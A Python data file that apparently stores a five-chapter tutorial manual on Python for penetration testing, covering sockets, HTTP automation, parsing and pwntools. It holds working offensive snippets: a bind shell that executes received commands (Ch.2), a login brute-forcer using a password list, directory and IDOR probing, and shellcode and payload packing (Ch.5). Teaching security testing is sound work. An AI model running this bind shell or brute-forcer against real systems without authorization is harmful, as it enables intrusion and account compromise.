"""The Python for Offensive Security Manual. Category: "Python"."""

PYTHON_MANUAL = [
    {
        "slug": "pym-01-setup-essentials",
        "category": "Python",
        "title": "Python Manual Ch.1 — Setup & Essentials",
        "summary": "Environments, the data types and control flow you actually use in security scripts.",
        "body": """**Why Python**
Python is the pentester's duct tape: fast to write, batteries included, and the language most exploits and tools are written in.

**Environment setup**
```
python3 --version
python3 -m venv venv && source venv/bin/activate   # isolated env
pip install requests scapy pwntools                 # common offensive libs
pipx install <cli-tool>                              # install CLI tools cleanly
```

**Core data types**
```
s = "target.com"; n = 443; flag = True
ports = [21, 22, 80, 443]            # list
host = {"ip": "10.0.0.5", "os": "linux"}   # dict
unique = set(ports)                   # set (dedupe)
```

**Control flow**
```
for p in ports:
    print(f"checking {p}")
if 443 in ports:
    print("https present")
while retries < 3:
    retries += 1
```

**Functions & the main guard**
```
def scan(host, port):
    return f"{host}:{port}"

if __name__ == "__main__":
    print(scan("10.0.0.5", 80))
```

**Files & CLI args**
```
import sys
target = sys.argv[1]                  # ./script.py 10.0.0.5
with open("hosts.txt") as f:
    for line in f:
        print(line.strip())
```

**f-strings & formatting (use everywhere)**
```
print(f"[+] {host} port {port} open")
```""",
    },
    {
        "slug": "pym-02-sockets-networking",
        "category": "Python",
        "title": "Python Manual Ch.2 — Sockets & Networking",
        "summary": "Raw TCP/UDP with the socket module: scanners, banner grabbers, and shells.",
        "body": """**The socket module**
```
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)  # TCP
s.settimeout(2)
```

**A minimal port scanner**
```
import socket
host = "10.0.0.5"
for port in range(1, 1025):
    s = socket.socket()
    s.settimeout(0.5)
    if s.connect_ex((host, port)) == 0:
        print(f"[+] {port} open")
    s.close()
```
`connect_ex` returns 0 on success (no exception) — ideal for scanning.

**Threaded scanner (much faster)**
```
from concurrent.futures import ThreadPoolExecutor
import socket
def check(port):
    s = socket.socket(); s.settimeout(0.5)
    if s.connect_ex(("10.0.0.5", port)) == 0: print(f"{port} open")
    s.close()
with ThreadPoolExecutor(max_workers=200) as ex:
    ex.map(check, range(1, 65536))
```

**Banner grabbing**
```
s = socket.socket(); s.connect(("10.0.0.5", 22))
print(s.recv(1024).decode(errors="ignore"))   # SSH banner
```

**A tiny bind shell (lab/authorized only)**
```
import socket, subprocess
srv = socket.socket(); srv.bind(("0.0.0.0", 4444)); srv.listen(1)
conn, _ = srv.accept()
while True:
    cmd = conn.recv(1024).decode()
    out = subprocess.run(cmd, shell=True, capture_output=True)
    conn.send(out.stdout + out.stderr)
```

**UDP**
```
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
u.sendto(b"ping", ("10.0.0.5", 53))
```""",
    },
    {
        "slug": "pym-03-http-requests",
        "category": "Python",
        "title": "Python Manual Ch.3 — HTTP with requests",
        "summary": "Automate web testing: sessions, auth, fuzzing, and parsing responses.",
        "body": """**The requests library**
```
import requests
r = requests.get("https://target.com")
print(r.status_code, len(r.text))
print(r.headers["Server"])
```

**POST, headers, auth**
```
requests.post("https://t.com/login", data={"user":"admin","pass":"admin"})
requests.get(url, headers={"Authorization": "Bearer TOKEN"})
requests.get(url, verify=False)          # ignore TLS errors (lab)
```

**Sessions keep cookies**
```
s = requests.Session()
s.post("https://t.com/login", data={"u":"admin","p":"admin"})
print(s.get("https://t.com/dashboard").text)   # authenticated
```

**Directory brute-forcer**
```
import requests
for word in open("wordlist.txt"):
    path = word.strip()
    r = requests.get(f"https://t.com/{path}")
    if r.status_code != 404:
        print(f"[{r.status_code}] /{path}")
```

**Login brute-forcer**
```
for pw in open("rockyou.txt", errors="ignore"):
    pw = pw.strip()
    r = requests.post("https://t.com/login", data={"user":"admin","pass":pw})
    if "incorrect" not in r.text:
        print(f"[+] FOUND: {pw}"); break
```

**IDOR tester**
```
for i in range(1000, 1010):
    r = s.get(f"https://t.com/api/orders/{i}")
    if r.status_code == 200:
        print(f"accessible: order {i}")
```

**Proxy through Burp while scripting**
```
proxies = {"http":"http://127.0.0.1:8080","https":"http://127.0.0.1:8080"}
requests.get(url, proxies=proxies, verify=False)
```""",
    },
    {
        "slug": "pym-04-automation-parsing",
        "category": "Python",
        "title": "Python Manual Ch.4 — Automation, Parsing & Regex",
        "summary": "Run tools, parse their output, and extract exactly what you need.",
        "body": """**Running external tools**
```
import subprocess
out = subprocess.run(["nmap","-sV","10.0.0.5"], capture_output=True, text=True)
print(out.stdout)
```

**Regex — extract structured data**
```
import re
text = open("scan.txt").read()
ips = re.findall(r"(?:\\d{1,3}\\.){3}\\d{1,3}", text)
emails = re.findall(r"[\\w.+-]+@[\\w-]+\\.[\\w.-]+", text)
open_ports = re.findall(r"(\\d+)/tcp\\s+open", text)
```

**Parsing JSON (APIs)**
```
import requests, json
data = requests.get("https://api.t.com/users").json()
for u in data["users"]:
    print(u["id"], u["email"])
```

**Parsing HTML with BeautifulSoup**
```
from bs4 import BeautifulSoup
import requests
soup = BeautifulSoup(requests.get("https://t.com").text, "html.parser")
for a in soup.find_all("a"):
    print(a.get("href"))          # scrape links
for f in soup.find_all("form"):
    print(f.get("action"), [i.get("name") for i in f.find_all("input")])
```

**Reading/writing engagement data**
```
import csv
with open("hosts.csv") as f:
    for row in csv.DictReader(f):
        print(row["ip"], row["service"])
```

**Argparse for proper CLI tools**
```
import argparse
p = argparse.ArgumentParser()
p.add_argument("target"); p.add_argument("-p","--ports", default="1-1000")
args = p.parse_args()
print(args.target, args.ports)
```""",
    },
    {
        "slug": "pym-05-pwntools-packaging",
        "category": "Python",
        "title": "Python Manual Ch.5 — pwntools & Shipping Tools",
        "summary": "Exploit development with pwntools and turning scripts into shareable tools.",
        "body": """**pwntools — the exploit-dev toolkit**
```
from pwn import *
# connect to a service
io = remote("10.0.0.5", 4444)
io.sendline(b"id")
print(io.recvline())
# local binary
p = process("./vuln")
```

**Cyclic patterns (find the offset)**
```
from pwn import *
cyclic(200)                 # generate a De Bruijn pattern
cyclic_find(0x61616174)     # find the offset of a crash value
```

**Packing addresses**
```
payload = b"A"*76 + p32(0xdeadbeef)   # 32-bit little-endian
payload = b"A"*40 + p64(0x401176)     # 64-bit
```

**Shellcraft & context**
```
context.arch = "amd64"
shell = asm(shellcraft.sh())   # assemble /bin/sh shellcode
```

**ELF inspection**
```
e = ELF("./vuln")
print(hex(e.symbols["main"]))
print(hex(e.got["puts"]), hex(e.plt["puts"]))
```

**Packaging your tool**
```
# requirements.txt pins deps
pip freeze > requirements.txt
# make it executable
chmod +x mytool.py
# shebang at top:  #!/usr/bin/env python3
# share via pipx:
pipx install .
```

**Good tool hygiene**
- Add `-h/--help` with argparse.
- Fail cleanly with messages, not tracebacks.
- Keep one tool = one job.
- Log actions (for your report) with the `logging` module.

You now have the full offensive Python stack: sockets, HTTP, automation, parsing and exploit dev. Build small, sharp tools and reuse them across engagements.""",
    },
]
